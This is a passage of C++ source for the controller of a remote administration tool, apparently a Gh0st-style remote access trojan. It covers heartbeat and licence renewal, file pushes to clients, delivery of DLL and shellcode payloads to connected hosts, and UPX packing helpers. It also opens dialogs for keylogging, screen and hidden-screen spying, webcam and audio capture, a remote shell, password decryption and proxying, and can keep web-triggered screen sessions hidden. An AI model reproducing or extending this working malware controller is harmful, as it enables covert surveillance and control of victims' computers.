    int day = atoi(renewal.ExpireDate.substr(6, 2).c_str());
    CTime expireTime(year, month, day, 0, 0, 0);
    CTime now = CTime::GetCurrentTime();
    CTime today(now.GetYear(), now.GetMonth(), now.GetDay(), 0, 0, 0);
    CTimeSpan span = expireTime - today;
    int days = (int)span.GetDays();
    if (days <= 0) days = 1;

    // 构建并发送 CMD_AUTHORIZATION
    if (source) {
        Mprintf("[%s] 自动下发续期: %s, %s -> %s, %d并发数\n",
                source, sn.c_str(), currentExpire.c_str(), renewal.ExpireDate.c_str(), renewal.HostNum);
    } else {
        Mprintf("自动下发续期: %s, %s -> %s, %d并发数\n",
                sn.c_str(), currentExpire.c_str(), renewal.ExpireDate.c_str(), renewal.HostNum);
    }

    BYTE bToken[32] = { CMD_AUTHORIZATION };
    unsigned short usDays = (unsigned short)days;
    unsigned short num = (unsigned short)renewal.HostNum;
    uint32_t tm = clock();
    memcpy(bToken + 1, &usDays, sizeof(usDays));
    memcpy(bToken + 3, &num, sizeof(num));
    memcpy(bToken + 8, &tm, sizeof(tm));
    uint64_t signature = SignMessage(m_superPass, bToken, 12);
    memcpy(bToken + 12, &signature, sizeof(signature));
    ctx->Send2Client(bToken, sizeof(bToken));

    // 配额递减，配额用完后自动清除预设续期记录
    // 注意：必须在这里处理，因为心跳中的 SN 和请求中的 deviceID 可能不同
    bool hasRemainingQuota = DecrementPendingQuota(sn);
    Mprintf("[HEARTBEAT] 续期下发完成: %s, 剩余配额: %s\n", sn.c_str(), hasRemainingQuota ? "有" : "无");

    // 提示续期已下发
    std::string expireFmt = renewal.ExpireDate.substr(0, 4) + "-" +
                            renewal.ExpireDate.substr(4, 2) + "-" +
                            renewal.ExpireDate.substr(6, 2);
    std::string tip = sn + g_Lang.Get(std::string(" 已自动续期至 ")) + expireFmt;
    PostMessageA(WM_SHOWMESSAGE, (WPARAM)new CharMsg(tip.c_str()), NULL);
}

void CMy2015RemoteDlg::UpdateActiveWindow(CONTEXT_OBJECT* ctx)
{
    auto clientID = ctx->GetClientID();
    auto host = FindHost(clientID);
    if (!host) {
        // TODO: 不要简单地主动关闭连接
        ctx->CancelIO();
        Mprintf("UpdateActiveWindow failed: %s \n", ctx->GetPeerName().c_str());
        return;
    }

    Heartbeat hb;
    ctx->InDeCompressedBuffer.CopyBuffer(&hb, sizeof(Heartbeat), 1);

    // 回复心跳
    // if(0)
    {
        // 检查是否为 V2 授权
        std::string hmacV2(hb.PwdHmacV2);
        // 去除末尾空字符
        while (!hmacV2.empty() && hmacV2.back() == '\0')
            hmacV2.pop_back();

        // 统一的 V1/V2 授权验证
        std::string ip = ctx->GetClientData(ONLINELIST_IP);
        auto [authorized, isV2, isTrail, expired] = VerifyClientAuth(host, hb.SN, hb.Passcode, hb.PwdHmac, hmacV2, ip, "HB");
        (void)expired;  // 心跳不需要处理过期续期

        // 检查并发送预设续期（多点验证）
        SendPendingRenewal(ctx, hb.SN, hb.Passcode, "Heartbeat");
		int authStatus = authorized ? (!m_v2KeyPath.empty() ? AUTHED_BY_SUPER : AUTHED_BY_ADMIN) : UNAUTHORIZED;
        HeartbeatACK ack = { hb.Time, (char)authStatus, (char)isTrail };
        if (authorized) {
            std::string authorization = isV2 ? LoadLicenseAuthorization(hb.SN) : BuildV1Authorization(hb.SN, true);
            memcpy(ack.Authorization, authorization.c_str(), authorization.length());
        }
        BYTE buf[sizeof(HeartbeatACK) + 1] = { CMD_HEARTBEAT_ACK};
        memcpy(buf + 1, &ack, sizeof(HeartbeatACK));
        ctx->Send2Client(buf, sizeof(buf));
        ctx->SetLastHeartbeat(time(0));
    }

    CLock L(m_cs);
    // 使用索引快速查找
    auto indexIt = m_ClientIndex.find(clientID);
    if (indexIt != m_ClientIndex.end() && indexIt->second < m_HostList.size()) {
        context* id = m_HostList[indexIt->second];
        if (id) {
            bool changed = false;
            // 只在数据变化时标记 dirty
            CString oldActiveWnd = ctx->GetClientData(ONLINELIST_LOGINTIME);
            if (oldActiveWnd != hb.ActiveWnd) {
                ctx->SetClientData(ONLINELIST_LOGINTIME, hb.ActiveWnd);
                changed = true;
            }
            if (hb.Ping > 0) {
                CString newPing = std::to_string(hb.Ping).c_str();
                if (ctx->GetClientData(ONLINELIST_PING) != newPing) {
                    ctx->SetClientData(ONLINELIST_PING, newPing);
                    changed = true;
                }
            }
            CString newVideo = hb.HasSoftware ? _TR("有") : _TR("无");
            if (ctx->GetClientData(ONLINELIST_VIDEO) != newVideo) {
                ctx->SetClientData(ONLINELIST_VIDEO, newVideo);
                changed = true;
            }
            id->SetLastHeartbeat(time(0));
            if (changed) {
                m_DirtyClients.insert(clientID);

                // Notify web clients of device update
                if (WebService().IsRunning()) {
                    std::string rtt = hb.Ping > 0 ? std::to_string(hb.Ping) : "";
                    // Convert ANSI to UTF-8 for web
                    std::string activeWnd;
                    CString csActiveWnd(hb.ActiveWnd);
                    if (!csActiveWnd.IsEmpty()) {
                        int wlen = MultiByteToWideChar(CP_ACP, 0, csActiveWnd, -1, NULL, 0);
                        if (wlen > 0) {
                            std::wstring wstr(wlen - 1, L'\0');
                            MultiByteToWideChar(CP_ACP, 0, csActiveWnd, -1, &wstr[0], wlen);
                            int u8len = WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, NULL, 0, NULL, NULL);
                            if (u8len > 0) {
                                activeWnd.resize(u8len - 1);
                                WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, &activeWnd[0], u8len, NULL, NULL);
                            }
                        }
                    }
                    WebService().NotifyDeviceUpdate(clientID, rtt, activeWnd);
                }
            }
        }
    }
}

// 根据套接字端口寻找对应的在线主机, 返回在线主机 context
context* CMy2015RemoteDlg::FindHostNoLock(int port)
{
    // caller must hold m_cs lock
    for (auto i = m_HostList.begin(); i != m_HostList.end(); ++i) {
        if ((*i)->GetPort() == port) {
            return *i;
        }
    }
    return NULL;
}

context* CMy2015RemoteDlg::FindHost(int port)
{
    CLock L(m_cs);
    return FindHostNoLock(port);
}

// 根据ID寻找对应的在线主机, 返回在线主机 context
context* CMy2015RemoteDlg::FindHostNoLock(uint64_t id)
{
    // caller must hold m_cs lock
    for (auto i = m_HostList.begin(); i != m_HostList.end(); ++i) {
        if ((*i)->GetClientID() == id) {
            return *i;
        }
    }
    return NULL;
}

context* CMy2015RemoteDlg::FindHost(uint64_t id)
{
    CLock L(m_cs);
    return FindHostNoLock(id);
}

void CMy2015RemoteDlg::SendMasterSettings(CONTEXT_OBJECT* ctx, const MasterSettings& m)
{
    BYTE buf[sizeof(MasterSettings) + 1] = { CMD_MASTERSETTING };
    memcpy(buf+1, &m, sizeof(MasterSettings));

    if (ctx) {
        ctx->Send2Client(buf, sizeof(buf));
    } else {
        EnterCriticalSection(&m_cs);
        for (auto i = m_HostList.begin(); i != m_HostList.end(); ++i) {
            context* ContextObject = *i;
            if (!ContextObject->IsLogin())
                continue;
            ContextObject->Send2Client(buf, sizeof(buf));
        }
        LeaveCriticalSection(&m_cs);
    }
}

// V2 文件发送到客户端：回调数据结构
struct SendV2CallbackData {
    uint64_t clientID;  // 用客户端ID而不是指针，因为context可能被复用
    CDlgFileSend* dlg;
};

// V2 文件发送到客户端的回调函数
static bool SendFileChunkToClientV2(void* user, FileChunkPacketV2* chunk, unsigned char* data, int size)
{
    SendV2CallbackData* cbData = (SendV2CallbackData*)user;
    if (!cbData) {
        Mprintf("【V2传输】 回调数据为空\n");
        return false;
    }

    // 通过ID查找客户端，检查是否仍然在线
    context* ctx = g_2015RemoteDlg->FindHost(cbData->clientID);
    if (!ctx) {
        Mprintf("【V2传输】 客户端已断开 (clientID=%llu)，停止传输\n", cbData->clientID);
        return false;
    }

    // 发送数据
    BOOL sent = ctx->Send2Client(data, size);
    if (!sent) {
        Mprintf("【V2传输】 Send2Client 失败: size=%d, clientID=%llu\n", size, cbData->clientID);
    }

    // FILE_COMPLETE_V2 包结构不同，跳过进度更新
    if (data[0] == COMMAND_FILE_COMPLETE_V2) {
        Mprintf("【V2传输】 发送校验包\n");
        return sent != FALSE;
    }

    // 更新进度
    if (cbData->dlg && chunk) {
        BYTE* name = data + sizeof(FileChunkPacketV2);
        CString fileName((char*)name, (int)chunk->nameLength);
        cbData->dlg->UpdateProgress(fileName, FileProgressInfo(chunk));
    }

    return sent != FALSE;
}

void CMy2015RemoteDlg::SendFilesToClientV2(context* mainCtx, const std::vector<std::string>& files, const std::string& targetDir)
{
    if (!mainCtx || files.empty()) return;

    uint64_t clientID = mainCtx->GetClientID();

    // 检查是否有未完成的相同传输（复用 transferID 实现续传）
    uint64_t existingTransferID = 0;
    {
        std::lock_guard<std::mutex> lock(g_pendingTransfersV2Mtx);
        for (auto& pair : g_pendingTransfersV2) {
            if (pair.second.clientID == clientID && pair.second.files == files) {
                existingTransferID = pair.first;
                Mprintf("【V2传输】 找到未完成传输, 复用 transferID=%llu\n", existingTransferID);
                break;
            }
        }
    }

    if (existingTransferID) {
        // 复用已有的 transferID，无需等待客户端响应偏移（客户端会通过 COMMAND_FILE_QUERY_RESUME 回复）
        SendFilesToClientV2Internal(mainCtx, files, existingTransferID, {}, targetDir);
    } else {
        SendFilesToClientV2Internal(mainCtx, files, 0, {}, targetDir);
    }
}

// 内部实现，支持断点续传
void CMy2015RemoteDlg::SendFilesToClientV2Internal(context* mainCtx, const std::vector<std::string>& files,
    uint64_t resumeTransferID, const std::map<uint32_t, uint64_t>& startOffsets, const std::string& targetDir)
{
    if (!mainCtx || files.empty()) return;

    // 续传使用原transferID，新传输生成新ID
    uint64_t transferID = resumeTransferID ? resumeTransferID : GenerateTransferID();
    CONTEXT_OBJECT* ctxObj = dynamic_cast<CONTEXT_OBJECT*>(mainCtx);

    // 创建进度对话框
    CDlgFileSend* dlg = nullptr;
    if (ctxObj) {
        dlg = new CDlgFileSend(this, ctxObj->GetServer(), ctxObj, TRUE);
        dlg->m_bKeepConnection = TRUE;  // V2传输使用主连接，关闭对话框时不断开
        dlg->Create(IDD_DIALOG_FILESEND, GetDesktopWindow());
        dlg->ShowWindow(SW_HIDE);  // 首次显示由 UpdateProgress 触发
        dlg->SetWindowTextA(resumeTransferID ? _TR("续传文件 (V2)") : _TR("发送文件 (V2)"));
    }

    // 保存客户端ID（用于后续查找，因为context可能被复用）
    uint64_t clientID = mainCtx->GetClientID();

    // 保存传输状态（用于断点续传）
    if (!resumeTransferID) {
        std::lock_guard<std::mutex> lock(g_pendingTransfersV2Mtx);
        g_pendingTransfersV2[transferID] = { clientID, files, GetTickCount() };
        Mprintf("【V2传输】 保存传输状态, transferID=%llu, files=%zu\n", transferID, files.size());
    }

    // 先通知客户端准备接收（捕获当前目录）- 续传时或已指定目标目录时不需要
    if (!resumeTransferID && targetDir.empty()) {
        C2CPreparePacket prepare = {};
        prepare.cmd = COMMAND_C2C_PREPARE;
        prepare.transferID = transferID;
        prepare.srcClientID = 0;  // 主控端
        mainCtx->Send2Client((BYTE*)&prepare, sizeof(prepare));
        Mprintf("【V2传输】 通知客户端准备, transferID=%llu\n", transferID);
    }

    // 续传时先发送查询
    if (resumeTransferID) {
        // 构建续传查询包
        std::vector<std::pair<std::string, uint64_t>> fileInfos;
        for (const auto& f : files) {
            WIN32_FILE_ATTRIBUTE_DATA fad;
            if (GetFileAttributesExA(f.c_str(), GetFileExInfoStandard, &fad)) {
                uint64_t size = ((uint64_t)fad.nFileSizeHigh << 32) | fad.nFileSizeLow;
                // 提取文件名（不含路径）
                size_t pos = f.find_last_of("\\/");
                std::string name = (pos != std::string::npos) ? f.substr(pos + 1) : f;
                fileInfos.push_back({name, size});
            }
        }
        auto queryPkt = BuildResumeQuery(transferID, 0, clientID, fileInfos);
        if (!queryPkt.empty()) {
            mainCtx->Send2Client(queryPkt.data(), (UINT)queryPkt.size());
            Mprintf("【V2传输】 发送续传查询, transferID=%llu, files=%zu\n", transferID, fileInfos.size());
        }
    }

    // 在新线程中发送文件
    std::thread([this, clientID, files, transferID, dlg, startOffsets, resumeTransferID, targetDir]() {
        // 检查程序是否正在退出
        if (g_bAppExiting) return;

        // 等待客户端准备/响应
        if (resumeTransferID) {
            Sleep(500);  // 等待续传响应
        } else if (targetDir.empty()) {
            Sleep(500);  // 等待 COMMAND_C2C_PREPARE 处理完成（增加到500ms以支持Linux客户端）
        }

        // 再次检查退出标志
        if (g_bAppExiting) return;

        // 检查客户端是否还在线
        context* ctx = FindHost(clientID);
        if (!ctx) {
            Mprintf("【V2传输】 客户端已断开 (clientID=%llu)，取消传输\n", clientID);
            if (dlg) dlg->FinishFileSend(FALSE);
            return;
        }
        Mprintf("【V2传输】 开始传输, clientID=%llu, files=%zu\n", clientID, files.size());

        // 获取续传偏移（从全局状态）
        std::map<uint32_t, uint64_t> offsets = startOffsets;
        if (resumeTransferID && offsets.empty()) {
            // 尝试获取客户端响应的偏移
            if (WaitForResumeOffsets(offsets, 2500)) {
                Mprintf("【V2传输】 收到续传偏移: %zu 个文件\n", offsets.size());
            } else {
                Mprintf("【V2传输】 未收到续传偏移，从头开始\n");
            }
        }

        std::string hash = GetPwdHash();
        std::string hmac = GetHMAC(100);

        TransferOptionsV2 opts = {};
        opts.transferID = transferID;
        opts.srcClientID = 0;  // 服务端
        opts.dstClientID = clientID;
        opts.enableResume = false;  // 已手动处理
        opts.startOffsets = offsets;

        // 使用包含对话框的回调数据（用clientID而不是指针）
        SendV2CallbackData cbData = { clientID, dlg };
        int result = FileBatchTransferWorkerV2(files, targetDir, &cbData, SendFileChunkToClientV2, nullptr, hash, hmac, opts);

        // 检查最终结果：传输函数返回0且客户端仍在线才算成功
        bool success = (result == 0) && (FindHost(clientID) != nullptr);
        Mprintf("【V2传输】 %s, transferID=%llu, result=%d\n", success ? "完成" : "失败", transferID, result);

        // 传输完成，清理状态
        if (success) {
            std::lock_guard<std::mutex> lock(g_pendingTransfersV2Mtx);
            g_pendingTransfersV2.erase(transferID);
        }

        // 通知完成（先检查程序是否正在退出）
        if (!g_bAppExiting && dlg && ::IsWindow(dlg->GetSafeHwnd())) {
            dlg->FinishFileSend(success);
        }
    }).detach();
}

// 处理客户端的续传请求（服务端是源）
void CMy2015RemoteDlg::HandleFileResumeRequest(CONTEXT_OBJECT* ctx, const BYTE* data, size_t len)
{
    if (len < sizeof(FileResumePacketV2)) {
        Mprintf("[V2续传] 请求包太短: %zu\n", len);
        return;
    }

    const FileResumePacketV2* pkt = (const FileResumePacketV2*)data;
    uint64_t transferID = pkt->transferID;
    uint64_t clientID = pkt->dstClientID;

    // 查找待续传的传输
    PendingTransferV2 transfer;
    {
        std::lock_guard<std::mutex> lock(g_pendingTransfersV2Mtx);
        auto it = g_pendingTransfersV2.find(transferID);
        if (it == g_pendingTransfersV2.end()) {
            Mprintf("[V2续传] 未找到传输记录: transferID=%llu\n", transferID);
            return;
        }
        transfer = it->second;
    }

    // 验证客户端ID
    if (transfer.clientID != clientID) {
        Mprintf("[V2续传] 客户端ID不匹配: 期望=%llu, 实际=%llu\n", transfer.clientID, clientID);
        return;
    }

    // 解析已接收的区间，计算起始偏移
    std::map<uint32_t, uint64_t> startOffsets;

    // 从请求中获取 receivedBytes 作为起始偏移
    // 注意：当前实现简化为单文件，使用 receivedBytes 作为偏移
    uint32_t fileIndex = pkt->fileIndex;
    uint64_t receivedBytes = pkt->receivedBytes;

    if (receivedBytes > 0) {
        startOffsets[fileIndex] = receivedBytes;
        Mprintf("[V2续传] 文件 %u 从偏移 %llu 开始续传\n", fileIndex, receivedBytes);
    }

    // 获取当前客户端的 context（可能已经是新的连接）
    context* mainCtx = FindHost(clientID);
    if (!mainCtx) {
        Mprintf("[V2续传] 客户端不在线: %llu\n", clientID);
        return;
    }

    Mprintf("[V2续传] 开始续传: transferID=%llu, files=%zu\n", transferID, transfer.files.size());

    // 调用内部函数开始续传
    SendFilesToClientV2Internal(mainCtx, transfer.files, transferID, startOffsets);
}

bool isAllZeros(const BYTE* data, int len)
{
    for (int i = 0; i < len; ++i)
        if (data[i])
            return false;
    return true;
}

BOOL CMy2015RemoteDlg::SendServerDll(CONTEXT_OBJECT* ContextObject, bool isDLL, bool is64Bit)
{
    auto id = is64Bit ? PAYLOAD_DLL_X64 : PAYLOAD_DLL_X86;
    auto buf = isDLL ? m_ServerDLL[id] : m_ServerBin[id];
    if (buf->length()) {
        // 检查旧客户端是否能接收大 DLL (旧 test.cpp 客户端 bufSize=4MB)
        // 注：SHELLCODE 请求来自 main.c，一直是 8MB，不需要检查
        const size_t OLD_CLIENT_MAX_SIZE = 4 * 1024 * 1024;
        if (isDLL && buf->length() > OLD_CLIENT_MAX_SIZE) {
            Mprintf("[SendServerDll] DLL size %.2f MB: use TinyRunDLL instead.\n", buf->length()/1024.);
			buf = is64Bit ? m_TinyRun[PAYLOAD_DLL_X64] : m_TinyRun[PAYLOAD_DLL_X86];
        }
        // 只有发送了IV的加载器才支持AES加密
        int len = ContextObject->InDeCompressedBuffer.GetBufferLength();
        bool hasIV = len >= 32 && !isAllZeros(ContextObject->InDeCompressedBuffer.GetBuffer(16), 16);
        char md5[33] = {};
        memcpy(md5, (char*)ContextObject->InDeCompressedBuffer.GetBuffer(32), max(0,min(32, len-32)));
        if (!buf->MD5().empty() && md5 != buf->MD5()) {
            ContextObject->Send2Client(buf->Buf(), buf->length(!hasIV));
            return TRUE;
        } else {
            ContextObject->Send2Client( buf->Buf(), 6 /* data not changed */);
        }
    }
    return FALSE;
}


LRESULT CMy2015RemoteDlg::OnOpenScreenSpyDialog(WPARAM wParam, LPARAM lParam)
{
    CONTEXT_OBJECT* ContextObject = (CONTEXT_OBJECT*)lParam;
    LPBYTE p = ContextObject->InDeCompressedBuffer.GetBuffer(41);
    LPBYTE q = ContextObject->InDeCompressedBuffer.GetBuffer(49);
    uint64_t clientID = p ? *((uint64_t*)p) : 0;
    uint64_t dlgID = q ? *((uint64_t*)q) : 0;
    auto mainCtx = clientID ? FindHost(clientID) : NULL;
    CDialogBase* dlg = dlgID ? (DialogBase*)dlgID : NULL;
    if (mainCtx) ContextObject->SetPeerName(mainCtx->GetClientData(ONLINELIST_IP).GetString());
    if (dlg) {
        if (GetRemoteWindow(dlg))
            return dlg->UpdateContext(ContextObject, clientID);
        Mprintf("收到远程桌面打开消息, 对话框已经销毁: %llu\n", dlgID);
        BYTE bToken = COMMAND_BYE;
        return ContextObject->Send2Client(&bToken, 1) ? 0 : 0x20260223;
    }
    if (clientID && WebService().IsRunning() && WebService().IsWebTriggered(clientID) && WebService().GetHideWebSessions()) {
        return OpenDialog<CScreenSpyDlg, IDD_DIALOG_SCREEN_SPY, SW_HIDE>(wParam, lParam);
    }
    return OpenDialog<CScreenSpyDlg, IDD_DIALOG_SCREEN_SPY, SW_SHOWMAXIMIZED>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenFileManagerDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CFileManagerDlg, IDD_FILE>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenTalkDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CTalkDlg, IDD_DIALOG_TALK>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenShellDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CShellDlg, IDD_DIALOG_SHELL>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenTerminalDialog(WPARAM wParam, LPARAM lParam)
{
    // 复用 ShellDlg 的对话框模板，TerminalDlg 会在初始化时替换 Edit 为 WebView2
    return OpenDialog<CTerminalDlg, IDD_DIALOG_SHELL>(wParam, lParam);
}


LRESULT CMy2015RemoteDlg::OnOpenSystemDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CSystemDlg, IDD_DIALOG_SYSTEM>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenAudioDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CAudioDlg, IDD_DIALOG_AUDIO>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenServicesDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CServicesDlg, IDD_DIALOG_SERVICES>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenRegisterDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CRegisterDlg, IDD_DIALOG_REGISTER>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenVideoDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CVideoDlg, IDD_DIALOG_VIDEO>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenKeyboardDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CKeyBoardDlg, IDD_DLG_KEYBOARD>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenProxyDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CProxyMapDlg, IDD_PROXY>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenHideScreenDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CHideScreenSpyDlg, IDD_SCREEN>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenMachineManagerDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CMachineDlg, IDD_MACHINE>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenChatDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CChat, IDD_CHAT>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenDecryptDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<DecryptDlg, IDD_DIALOG_DECRYPT>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenFileMgrDialog(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<file::CFileManagerDlg, IDD_FILE_WINOS>(wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnOpenDrawingBoard(WPARAM wParam, LPARAM lParam)
{
    return OpenDialog<CDrawingBoard, IDD_DRAWING_BOARD>(wParam, lParam);
}

BOOL CMy2015RemoteDlg::OnHelpInfo(HELPINFO* pHelpInfo)
{
    OnAbout();
    return TRUE;
}


BOOL CMy2015RemoteDlg::PreTranslateMessage(MSG* pMsg)
{
    if (pMsg->message == WM_KEYDOWN && pMsg->wParam == VK_RETURN) {
        return TRUE;
    }

    // Ctrl+F 显示搜索栏
    if (pMsg->message == WM_KEYDOWN && pMsg->wParam == 'F' &&
        (GetKeyState(VK_CONTROL) & 0x8000)) {
        if (!m_pSearchBar) {
            m_pSearchBar = new CSearchBarDlg(this);
        }
        m_pSearchBar->Show();
        return TRUE;
    }

    if ((pMsg->message == WM_LBUTTONDOWN || pMsg->message == WM_RBUTTONDOWN) && m_pFloatingTip) {
        HWND hTipWnd = m_pFloatingTip->GetSafeHwnd();
        if (::IsWindow(hTipWnd)) {
            CPoint pt(pMsg->pt);
            CRect tipRect;
            ::GetWindowRect(hTipWnd, &tipRect);
            if (!tipRect.PtInRect(pt)) {
                DeletePopupWindow(TRUE);
            }
        }
    }

    return __super::PreTranslateMessage(pMsg);
}

LRESULT CMy2015RemoteDlg::WindowProc(UINT message, WPARAM wParam, LPARAM lParam)
{
    // WM_COMMAND 不计时
    if (message == WM_COMMAND) {
        return __super::WindowProc(message, wParam, lParam);
    }

    auto start = std::chrono::steady_clock::now();

    LRESULT result = __super::WindowProc(message, wParam, lParam);

    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::steady_clock::now() - start).count();

    if (ms > m_TraceTime) {
        if (message >= WM_USER) {
            Mprintf("[BLOCKED] WM_USER + %d 阻塞: %lld ms\n", message - WM_USER, ms);
        } else {
            Mprintf("[BLOCKED] MSG 0x%04X (%d) 阻塞: %lld ms\n", message, message, ms);
        }
    }

    return result;
}

void CMy2015RemoteDlg::OnOnlineShare()
{
    CInputDialog dlg(this);
    dlg.Init(_TR("分享主机"), _TR("输入<IP:PORT>地址:"));
    dlg.SetHistoryKey("ShareAddress");
    if (dlg.DoModal() != IDOK || dlg.m_str.IsEmpty())
        return;
    if (dlg.m_str.GetLength() >= 250) {
        MessageBoxL("字符串长度超出[0, 250]范围限制!", "提示", MB_ICONINFORMATION);
        return;
    }
    CharMsg* buf = new CharMsg(dlg.m_str.GetLength()+1);
    memcpy(buf->data, dlg.m_str, dlg.m_str.GetLength());
    buf->data[dlg.m_str.GetLength()] = 0;
    PostMessageA(WM_SHARE_CLIENT, (WPARAM)buf, NULL);
}

LRESULT CMy2015RemoteDlg::ShareClient(WPARAM wParam, LPARAM lParam)
{
    CharMsg* buf = (CharMsg*)wParam;
    int len = strlen(buf->data);
    BYTE bToken[_MAX_PATH] = { COMMAND_SHARE };
    // 目标主机类型
    bToken[1] = SHARE_TYPE_YAMA;
    memcpy(bToken + 2, buf->data, len);
    lParam ? SendAllCommand(bToken, sizeof(bToken)) : SendSelectedCommand(bToken, sizeof(bToken));
    if(buf->needFree) delete buf;
    return S_OK;
}

void CMy2015RemoteDlg::OnToolAuth()
{
    CPwdGenDlg dlg;
    std::string hardwareID = GetHardwareID();
    std::string hashedID = hashSHA256(hardwareID);
    std::string deviceID = getFixedLengthID(hashedID);
    dlg.m_sDeviceID = deviceID.c_str();
    dlg.m_sUserPwd = m_superPass.c_str();

    dlg.DoModal();

    if (!dlg.m_sUserPwd.IsEmpty() && !dlg.m_sPassword.IsEmpty()) {
        m_superPass = dlg.m_sUserPwd;
        if (deviceID.c_str() == dlg.m_sDeviceID) {
            m_nMaxConnection = dlg.m_nHostNum;
            THIS_APP->UpdateMaxConnection(m_nMaxConnection);
        }
    }
}

void CMy2015RemoteDlg::OnMainProxy()
{
    EnterCriticalSection(&m_cs);
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    while (Pos) {
        int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
        context* ContextObject = GetContextByListIndex(iItem);
        if (!ContextObject) continue;
        BYTE cmd[] = { COMMAND_PROXY };
        ContextObject->Send2Client( cmd, sizeof(cmd));
        break;
    }
    LeaveCriticalSection(&m_cs);
}

void CMy2015RemoteDlg::OnOnlineHostnote()
{
    CInputDialog dlg(this);
    dlg.Init(_TR("修改备注"), _TR("请输入主机备注: "));
    if (dlg.DoModal() != IDOK || dlg.m_str.IsEmpty()) {
        return;
    }
    if (dlg.m_str.GetLength() >= 64) {
        MessageBoxL("备注信息长度不能超过64个字符", "提示", MB_ICONINFORMATION);
        dlg.m_str = dlg.m_str.Left(63);
    }
    BOOL modified = FALSE;
    uint64_t key = 0;
    EnterCriticalSection(&m_cs);
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    while (Pos) {
        int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
        context* ContextObject = GetContextByListIndex(iItem);
        if (!ContextObject) continue;
        m_ClientMap->SetClientMapData(ContextObject->GetClientID(), MAP_NOTE, dlg.m_str);
        // 虚拟列表：刷新该行以显示新备注
        m_CList_Online.RedrawItems(iItem, iItem);
        modified = TRUE;
    }
    LeaveCriticalSection(&m_cs);
    if (modified) {
        m_ClientMap->SaveToFile(GetDbPath());
    }
}


char* ReadFileToBuffer(const std::string &path, size_t& outSize)
{
    // 打开文件
    std::ifstream file(path, std::ios::binary | std::ios::ate); // ate = 跳到末尾获得大小
    if (!file) {
        return nullptr;
    }

    // 获取文件大小并分配内存
    std::streamsize size = file.tellg();
    file.seekg(0, std::ios::beg);
    char* buffer = new char[size];

    // 读取文件到 buffer
    if (!file.read(buffer, size)) {
        delete[] buffer;
        return nullptr;
    }

    outSize = static_cast<size_t>(size);
    return buffer;
}

//////////////////////////////////////////////////////////////////////////
// UPX

BOOL WriteBinaryToFile(const char* path, const char* data, ULONGLONG size, LONGLONG offset)
{
    std::string filePath = path;
    std::fstream outFile;

    if (offset == 0) {
        // offset=0 时截断文件，等同覆盖写入
        outFile.open(filePath, std::ios::binary | std::ios::out | std::ios::trunc);
    } else if (offset == -1) {
        // offset=-1 时追加写入
        outFile.open(filePath, std::ios::binary | std::ios::out | std::ios::app);
    } else {
        // 非0偏移，保留原内容，定位写入
        outFile.open(filePath, std::ios::binary | std::ios::in | std::ios::out);

        // 文件不存在时创建
        if (!outFile) {
            outFile.open(filePath, std::ios::binary | std::ios::out);
        }
    }

    if (!outFile) {
        Mprintf("Failed to open or create the file: %s.\n", filePath.c_str());
        return FALSE;
    }

    // 追加模式不需要 seekp, 其他情况定位到指定位置
    if (offset != -1) {
        // 定位到指定位置
        outFile.seekp(offset, std::ios::beg);

        // 验证 seekp 是否成功
        if (outFile.fail()) {
            Mprintf("Failed to seek to offset %llu.\n", offset);
            outFile.close();
            return FALSE;
        }
    }

    // 写入二进制数据
    outFile.write(data, size);

    if (outFile.good()) {
        Mprintf("Binary data written successfully to %s.\n", filePath.c_str());
    } else {
        Mprintf("Failed to write data to file.\n");
        outFile.close();
        return FALSE;
    }

    outFile.close();
    return TRUE;
}

int run_cmd(std::string cmdLine)
{
    STARTUPINFOA si = { sizeof(si) };
    si.dwFlags |= STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = { 0 };
    BOOL success = CreateProcessA(
                       NULL,
                       &cmdLine[0],  // 注意必须是非 const char*
                       NULL, NULL, FALSE,
                       0, NULL, NULL, &si, &pi
                   );

    if (!success) {
        Mprintf("Failed to run UPX. Error: %d\n", GetLastError());
        return -1;
    }

    WaitForSingleObject(pi.hProcess, INFINITE);

    DWORD exitCode;
    GetExitCodeProcess(pi.hProcess, &exitCode);

    SAFE_CLOSE_HANDLE(pi.hProcess);
    SAFE_CLOSE_HANDLE(pi.hThread);

    return static_cast<int>(exitCode);
}

int run_upx(const std::string& upx, const std::string &file, bool isCompress)
{
